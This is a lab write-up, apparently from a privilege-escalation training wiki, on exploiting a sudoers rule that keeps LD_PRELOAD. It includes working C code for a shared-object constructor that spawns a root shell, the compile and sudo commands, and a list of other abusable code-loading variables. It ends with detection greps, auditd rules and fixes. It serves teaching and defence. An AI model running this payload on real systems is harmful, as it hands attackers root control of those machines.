# C03 · Station C — `env_keep += "LD_PRELOAD"` · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-B-Writable-Sudo-Script]] · **Next:** [[C03-Station-D-Sudo-Wildcard-Symlink]]
> **Host:** `hollow-dmz-01` · **Target binary:** `/usr/sbin/rtr-health` (not SUID, just root-owned)
> **In one line:** sudo normally wipes `LD_PRELOAD` from the environment. **`env_keep` opts it back in.** The loader honors `LD_PRELOAD` on **non-SUID** binaries. Combine both → our `.so` runs as root before `main()`.

> **Jargon kit — skim this once:**
> - **`LD_PRELOAD`** — an environment variable: *"before any other library, load this `.so`"*. Used legitimately for debugging/profiling. Abused for code injection.
> - **ld.so / the loader** — the program the kernel hands control to *before* `main()`. It loads every `.so` the binary needs.
> - **`AT_SECURE`** — a kernel flag the loader checks. When set (=1), it means *"this process is more privileged than the thing that `execve`'d it — strip all dangerous env vars"*. Set on SUID binaries. **Not** set when sudo calls `execve` cleanly (because sudo *is* root already — nothing to protect against).
> - **`env_reset`** (sudo default) — sudo scrubs the environment before launching the command, keeping a tiny safe list.
> - **`env_keep`** — sudoers syntax: *"keep *these* extra variables across sudo"*. Punches a hole in `env_reset`.
> - **Constructor** — a function tagged `__attribute__((constructor))` that the loader runs automatically when its `.so` is mapped, **before `main()`**.

Sudo's cousin of [[C01-Station-E-Shared-Object-Hijack]]: same loader mechanism, different trigger (sudo instead of SUID).

---

## 0. Concept primer — read this if `LD_PRELOAD` is new to you

The exploit below is three tiny commands. But if you don't understand *why* they work, you've memorised a trick, not learned a skill. This section builds the mental model from zero. Skip it only if `LD_PRELOAD` and "the loader runs before `main()`" already feel obvious.

### 0.1 Dynamic linking — your program borrows code it doesn't contain

When a C program calls `printf()`, the code for `printf` is **not inside your binary**. It lives in a shared library on the system — `libc.so`, the C standard library. Your binary only carries a note: *"I need `printf` — resolve it at runtime."*

So a program like `rtr-health` is really **two pieces**:

- **your binary** (tiny — just `main`), and
- the **shared libraries** it borrows functions from (`libc.so`, …).

Something has to glue them together *every time the program starts*. That something is the **dynamic linker/loader** — a program called `ld.so` (or `ld-linux-x86-64.so`).

### 0.2 The loader runs *before* your `main()` — this is the whole exploit

When you run `rtr-health`, the kernel doesn't jump straight to your `main()`. It starts **`ld.so` first**, whose job is:

1. Read the binary; see which libraries it needs.
2. Find those `.so` files on disk.
3. Load them into the process's memory.
4. Wire up every borrowed call (`printf` → the real address inside libc).
5. **Only then** hand control to your `main()`.

> **Burn this in:** the loader is code that runs *inside your process, as root if the process is root, before `main()` executes.* Everything that follows is about hijacking step 2–3.

### 0.3 `LD_PRELOAD` — a legit loader feature

`LD_PRELOAD` is an **environment variable** the loader reads. It means:

> *"Before you load any normal library, load **this** `.so` first — and let its functions win."*

Because the preloaded library loads *first*, if it defines a function with the same name as a real one (`malloc`, `printf`, …), **your version is called instead** of the system's. This is called *function interposition*.

This is a **real, useful feature**, not a hacker invention:

| Legit use | What it preloads for |
|---|---|
| `valgrind` | intercept every `malloc`/`free` to catch memory leaks |
| `libfaketime` | make a program think the clock says a different date |
| `jemalloc`/`tcmalloc` | swap the memory allocator without recompiling |
| tracing wrappers | log every network/file call an app makes |

The feature isn't the bug. The bug is **trust**: `LD_PRELOAD` lets *whoever sets the environment variable* inject code into the process.

### 0.4 The weapon — a constructor that runs on load

You don't even need the target program to *call* your function. In C you can mark a function to run **automatically the instant your library is loaded**, before `main()`:

```c
__attribute__((constructor))
void run_me_first(void) {
    /* fires the moment this .so is mapped into the process */
}
```

Now chain the three facts:

- the **loader** loads libraries before `main()` (0.2),
- **`LD_PRELOAD`** tells it to load *your* library first (0.3),
- your library has a **constructor** that runs on load (0.4).

So the instant the loader honors your `LD_PRELOAD`, **your constructor runs inside that process.** If the process is root, your code runs as root. `rtr-health`'s own `printf("system OK")` never even gets to run.

### 0.5 "How is this *attacker*-controlled?" — the part you asked about

Two things in this attack are **entirely yours to control**:

1. **The `.so` file.** *You* write it, *you* compile it, *you* choose what its constructor does (here: spawn a root shell). It's just a file in `/tmp` that you own.
2. **The environment variable.** Environment variables are set by **whoever launches the program** — and that's you. When you type `sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health`, *you* are the one putting `LD_PRELOAD` into the command's environment.

You own **both** the code *and* the instruction that loads it. The only question left is: **does the privileged (root) process keep your `LD_PRELOAD`, or throw it away?**

### 0.6 Why this normally FAILS (the boundary you're about to find broken)

On a correctly configured box, two separate guards stop you — understanding them is what makes you a defender, not just a button-pusher:

- **SUID binaries:** the loader **ignores `LD_PRELOAD`** when a program runs as a different user than the one who launched it. The kernel sets a flag called **`AT_SECURE=1`**, and `ld.so` reacts by stripping every dangerous env var. Without this, *every* SUID binary on Earth would be a one-line root shell.
- **`sudo` by default:** sudo runs with **`env_reset`**, which **wipes almost your entire environment** before running the command as root. Your `LD_PRELOAD` lands in the trash. sudo treats your env as untrusted *on purpose* — that is a privilege boundary.

So normally: you set `LD_PRELOAD`, root never sees it, dead end.

**This station is the story of an admin who broke the second guard.** One sudoers line — `env_keep += "LD_PRELOAD"` — tells sudo *"wipe the environment… except keep `LD_PRELOAD`."* That single exception carries your attacker-controlled variable straight across the boundary into root's process. And because `rtr-health` is **not** SUID (so `AT_SECURE=0`, the first guard never engages), the loader happily honors it. Both guards defeated — one by the admin's `env_keep`, the other by the target simply not being SUID.

Now the recon and exploit below will read like plain English. Keep §0.6 in mind — it's exactly what §6d and §9 come back to.

---

## 1. Mission brief

An admin added `env_keep += "LD_PRELOAD"` months ago *"to make a dev toolchain work under sudo"*. The dev toolchain has since been removed. The sudoers line is still there, and `rtr-health` — a tiny system-check binary — is reachable through NOPASSWD.

---

## 2. Recon

### 2.1 Read `sudo -l` — the *top* matters, not just the command list

```bash
labuser1@target-sudo:~$ sudo -l

Matching Defaults entries for labuser1 on target-sudo:
    env_reset, mail_badpass, secure_path=..., use_pty, env_keep+=LD_PRELOAD

User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /usr/sbin/rtr-health
    ... (other rules for other stations)
```

Two lines matter together:

| Line | Meaning |
|---|---|
| `env_keep+=LD_PRELOAD` | sudo will **forward** `LD_PRELOAD` from the caller's env (or the command line) into the target command. |
| `(ALL) NOPASSWD: /usr/sbin/rtr-health` | we can run `rtr-health` as root, no password. |

### 2.2 Confirm the target is *not* SUID

The attack **only** works against a non-SUID binary. Check:

```bash
labuser1@target-sudo:~$ ls -la /usr/sbin/rtr-health
-rwxr-xr-x 1 root root 70320 ... /usr/sbin/rtr-health          # ← no 's' in rws → NOT SUID

labuser1@target-sudo:~$ file /usr/sbin/rtr-health
/usr/sbin/rtr-health: ELF 64-bit LSB pie executable, x86-64, dynamically linked, ...
```

- **Not SUID** → `AT_SECURE` will be `0` → loader honors `LD_PRELOAD`.
- **Dynamically linked** → `ld.so` runs at startup → `LD_PRELOAD` has somewhere to land.

Both boxes checked. The attack lights up.

---

## 3. The flaw

**`env_keep += "LD_PRELOAD"` forwards attacker-controlled `LD_PRELOAD` into the target command's environment. The dynamic loader honors it (because the target is non-SUID, so `AT_SECURE=0`). Our preloaded `.so`'s constructor runs as root before `main()` is reached.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>sudo LD_PRELOAD=/tmp/pwn.so rtr-health"] --> B["<b>sudo</b><br/>checks sudoers"]
    B --> C{"LD_PRELOAD<br/>in env_keep?"}
    C -->|"YES → forward"| D["<b>sudo</b>: setuid(0)<br/>execve('rtr-health',<br/>env={LD_PRELOAD=/tmp/pwn.so,…})"]
    D --> E{"<b>kernel</b>:<br/>AT_SECURE ?"}
    E -->|"target is NOT SUID<br/>→ AT_SECURE = <b>0</b>"| F["<b>ld.so</b>: honor LD_PRELOAD<br/>load /tmp/pwn.so"]
    F -->|"map library,<br/>walk .init_array"| G["<b>pwn()</b> runs as root<br/>unsetenv LD_PRELOAD<br/>system('/bin/bash -p')"]
    G --> H["root shell lands<br/>in your terminal"]
    style F fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style H fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> **The key decision point is `AT_SECURE`.** If `rtr-health` were SUID, the kernel would set `AT_SECURE=1`, and `ld.so` would drop `LD_PRELOAD` on the floor. But it isn't — sudo *became* root the normal way, so the kernel sees "no privilege elevation here" and `AT_SECURE=0`. The loader trusts the env.

### The surprise, side-by-side

```bash
# BEFORE — a plain env var does nothing (sudo scrubs it unless env_keep lets it through)
labuser1@target-sudo:~$ LD_PRELOAD=/tmp/pwn.so sudo /usr/sbin/rtr-health
rtr-health: system OK                       # ← pwn.so was NOT loaded


# AFTER — set LD_PRELOAD on the sudo command line (env_keep lets it in)
labuser1@target-sudo:~$ sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health
root@target-sudo:~#                          # ← root shell before rtr-health's main() ran
root@target-sudo:~# id
uid=0(root) gid=0(root)
```

`sudo -l` gave `env_keep+=LD_PRELOAD` → sudo forwards command-line-set vars that are in the keep list. Without `env_keep`, neither form works.

### Full commands

**1. Write the payload.** One trap: `unsetenv("LD_PRELOAD")` first. Without it, every `fork()` the payload does inherits `LD_PRELOAD`, re-loads `pwn.so`, fires its constructor, which forks again — **exponential forkbomb until the OOM killer kills the box**. One line of C eliminates it.

```bash
cat > /tmp/pwn.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    unsetenv("LD_PRELOAD");   /* MANDATORY — see §6 */
    setuid(0);
    system("/bin/bash -p");
}
EOF
```

| Line | Purpose |
|---|---|
| `#include <stdlib.h>` | `unsetenv`, `system` |
| `#include <unistd.h>` | `setuid` |
| `__attribute__((constructor))` | run `pwn()` when the `.so` is mapped, **before `main()`** |
| `unsetenv("LD_PRELOAD")` | **mandatory** — strip the variable so child processes don't re-load us |
| `setuid(0)` | belt-and-braces (sudo already made us root) |
| `system("/bin/bash -p")` | spawn a root shell; `-p` keeps EUID at 0 |

**2. Compile as a shared object.**

```bash
gcc -shared -fPIC /tmp/pwn.c -o /tmp/pwn.so
```

- `-shared` → output a `.so`, not an executable.
- `-fPIC` → position-independent code (required for shared libraries).

**3. Fire it through sudo.**

```bash
sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health
```

You never see `rtr-health`'s "system OK" output — the constructor spawns bash before `main()` runs.

```bash
root@target-sudo:~# id
uid=0(root) gid=0(root)
root@target-sudo:~# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

---

## 5. Why it works

**One-line mechanic:** `env_keep` lets you hand sudo an environment variable; the loader honors `LD_PRELOAD` on non-SUID binaries; your constructor fires before `main()`, as root.

Four blocks hand off:

1. **Sudo forwards `LD_PRELOAD`.** `env_keep += "LD_PRELOAD"` tells sudo: *"keep this variable across the privilege transition."* Command-line form (`sudo VAR=X cmd`) is accepted because the variable is in `env_keep`.
2. **Sudo transitions cleanly.** Before `execve`, sudo does `setuid(0); setgid(0);`. The kernel sees sudo's calling UID *equals* the new UID (sudo did the transition *itself*), so `AT_SECURE` is **not** set.
3. **The loader honors `LD_PRELOAD` without `AT_SECURE`.** `ld.so` reads env vars. Because `AT_SECURE=0`, it loads `/tmp/pwn.so` into the process.
4. **Constructor runs first.** `__attribute__((constructor))` fires after relocation but before `main()`. Your `pwn()` runs: scrub `LD_PRELOAD`, `setuid(0)`, `system("/bin/bash -p")`. Root shell. `rtr-health`'s `main` never gets a chance.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `gcc` builds `/tmp/pwn.so` |
| 1 | labuser1 | `sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health` |
| 1 | sudo | sudoers says yes; `LD_PRELOAD` is in `env_keep` → forwarded |
| 1 | sudo | `setuid(0); execve("/usr/sbin/rtr-health", argv, {LD_PRELOAD=…, …})` |
| 1 | kernel | target is non-SUID; sudo already matched UIDs → **`AT_SECURE=0`** |
| 1 | ld.so (root) | reads `LD_PRELOAD`; loads `/tmp/pwn.so`; runs constructors |
| 1 | pwn() (root) | `unsetenv("LD_PRELOAD"); setuid(0); system("/bin/bash -p")` |
| 1 | /bin/bash -p (root) | interactive root prompt |

---

## 6. Pitfalls

### 6a. Forkbomb via recursive constructor loading (the classic)

**Do not** omit `unsetenv("LD_PRELOAD")`. Without it:

```
constructor fires → system("/bin/bash -p")
    → fork + execve /bin/sh -c "/bin/bash -p"
    → /bin/sh is non-SUID → loader honors LD_PRELOAD → re-loads pwn.so
    → constructor fires in the child → system(...) → fork again → ...
    → OOM killer tears the box down
```

You'll see the terminal hang and `docker ps` show the container stopped. `make reset-sudo` to recover. **One line of C saves the whole thing.**

### 6b. `-shared` AND `-fPIC`

Both flags required. Without them you get a linker error or an unusable binary.

### 6c. Command-line form vs exported env

Two forms both work *when the variable is in `env_keep`*:

```bash
# Form 1 — command-line (what we use):
sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health

# Form 2 — export then sudo:
export LD_PRELOAD=/tmp/pwn.so
sudo /usr/sbin/rtr-health
```

Form 2 is fragile — sudo is SUID, so the kernel strips `LD_PRELOAD` from sudo's *own* environment before sudo even starts; sudo then has no `LD_PRELOAD` to preserve. Form 1 (var assignment on the sudo command line) is the robust one.

### 6d. The target must NOT be SUID

The whole point: non-SUID → `AT_SECURE=0` → loader trusts env. If the admin had made `rtr-health` SUID instead of sudo'd, the kernel would set `AT_SECURE=1`, the loader would strip `LD_PRELOAD`, and the attack silently fails. The admin's design choice (sudo instead of SUID) was *good* — until they added `env_keep` for a code-loading var. The combination killed the non-SUID safety.

### 6e. Other `env_keep` entries worth the same attack

`LD_PRELOAD` is the famous one. Same pattern works for any **code-loading** variable:

| Variable | What it does |
|---|---|
| `LD_LIBRARY_PATH` | adds dirs to the loader's search path → hijack any `.so` the target loads |
| `LD_AUDIT` | register an audit library that gets a callback for every symbol resolution → arbitrary code |
| `PYTHONPATH` | if the sudo'd target is Python, prepend a dir with a malicious `os.py` |
| `PERL5LIB`, `RUBYLIB` | same, for Perl / Ruby |
| `BASH_ENV` | if the sudo'd target is `/bin/sh`, it points at a file sourced at startup → instant RCE |

Any one of these in `env_keep` = critical finding.

---

## 7. Blue team: detect

**One grep catches every instance of this bug class across sudoers:**

```bash
grep -rE 'env_keep.*\b(LD_PRELOAD|LD_LIBRARY_PATH|LD_AUDIT|PYTHONPATH|PERL5LIB|RUBYLIB|BASH_ENV)\b' \
     /etc/sudoers /etc/sudoers.d/ 2>/dev/null
```

Any match is critical. Wire this into the nightly compliance scan — it's a one-liner that's easy to automate.

**Runtime (auditd):** a root process `openat`-ing a `.so` out of `/tmp` is a strong signal.

```
-a always,exit -F arch=b64 -S openat -F euid=0 -F path=/tmp -k root_preload
```

Noisy but worth tuning. Review hits with `ausearch -k root_preload` — any shared-object load from a user-writable dir is suspicious.

**Secondary review:** any sudoers entry pointing at a **non-SUID** binary + any `env_keep` entry = the pair you want to never see on the same host.

---

## 8. Blue team: fix

**Immediate — remove the dangerous `env_keep`:**

```bash
sudo sed -i '/env_keep.*LD_PRELOAD/d' /etc/sudoers.d/rtr-c-env
```

**Structural:**

- **Never** add `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `PYTHONPATH`, `PERL5LIB`, `RUBYLIB`, or `BASH_ENV` to `env_keep`. They are **code-loading channels**.
- **If a specific workflow needs an env var preserved**, use a narrowly-scoped `Defaults!<cmd> env_keep = "SAFE_VAR"` (tagged syntax) for a **safe** variable only.
- **Prefer setting env in a wrapper.** If `rtr-health` really needs `FOO=bar`, write a wrapper that sets it from a trusted source; grant sudo on the wrapper. The caller can't influence what the wrapper builds.
  ```bash
  #!/bin/bash
  # /usr/local/sbin/with-dev-lib.sh
  export DEV_LIB_PATH=/usr/share/dev-tool/lib
  exec /usr/sbin/rtr-health "$@"
  ```
- **Diff `/etc/sudoers.d/` on every config-management run** and alert on new `env_keep` entries. Kills the bug class at planting time.

---

## 9. What you learned

- **`env_reset` is a safety net; `env_keep` bypasses it per variable.** Add a code-loading variable to `env_keep` and you've handed the caller the ability to run code as root through any sudo'd non-SUID binary. The safety lived in `env_reset` until you touched it.
- **`AT_SECURE` is the loader's privilege boundary.** Kernel sets it when the process is more privileged than its caller (SUID, file capabilities, LSM transitions). When set, the loader strips every dangerous env var. **Non-SUID sudo targets never trip it** — sudo's own privilege transition happens before `execve`.
- **Mandatory `unsetenv` in LD_PRELOAD exploits.** The forkbomb is a rite of passage; don't repeat it. One line of C in the constructor — file it away.
- **Every code-loading var is equivalent in intent.** `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `PYTHONPATH`, `PERL5LIB`, `RUBYLIB`, `BASH_ENV` — any of them in `env_keep` is critical. Compare [[C01-Station-E-Shared-Object-Hijack]] for the SUID variant (writable RPATH, loader honors for a different reason).
- **The audit is one grep.** The §7 one-liner catches every instance in `/etc/sudoers*`. If you adopt one rule from this chapter, make it that.

---

> Next: [[C03-Station-D-Sudo-Wildcard-Symlink]] — the rule is tight, the env is clean, the binary is harmless. The *pattern it matches against* is the hole.
> Related: [[C01-Station-E-Shared-Object-Hijack]] · [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
